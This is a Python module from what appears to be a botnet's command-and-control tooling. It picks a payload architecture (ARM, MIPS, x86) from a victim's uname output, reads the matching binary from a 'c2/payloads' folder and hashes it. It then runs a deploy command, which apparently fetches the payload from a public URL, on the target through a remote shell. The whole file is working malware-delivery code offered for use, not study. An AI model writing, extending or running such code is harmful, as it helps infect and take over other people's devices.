import hashlib, os
from . import common

ARCH = {
 "arm64": ["aarch64", "arm7"],
 "aarch64": ["aarch64", "arm7"],
 "armv7l": ["arm7", "arm"],
 "armv6l": ["arm", "arm7"],
 "arm": ["arm", "arm7"],
 "mips64": ["mips64", "mips"],
 "mips": ["mips", "mipsel"],
 "mipsel": ["mipsel", "mips"],
 "x86_64": ["x64", "x86"],
 "i686": ["x86", "x64"],
 "i386": ["x86", "x64"],
}

def pick(uname):
    u = (uname or "").lower()
    for k in sorted(ARCH, key=len, reverse=True):
        if k in u:
            return ARCH[k]
    return ["x86"]

def meta(arch):
    f = os.path.join(os.path.dirname(__file__), "..", "c2", "payloads", arch)
    if not os.path.exists(f):
        return None
    b = open(f, "rb").read()
    return len(b), hashlib.sha256(b).hexdigest()

async def push(mod, ip, port, arch, token, pub=None):
    m = meta(arch)
    if not m:
        return False
    sz, sh = m
    cmd = common.SHELL_DEPLOY.format(u=pub or common.PUB, a=arch, t=token, sz=sz, sh=sh)
    try:
        await mod.shell(ip, port, cmd)
    except Exception:
        return False
    return True
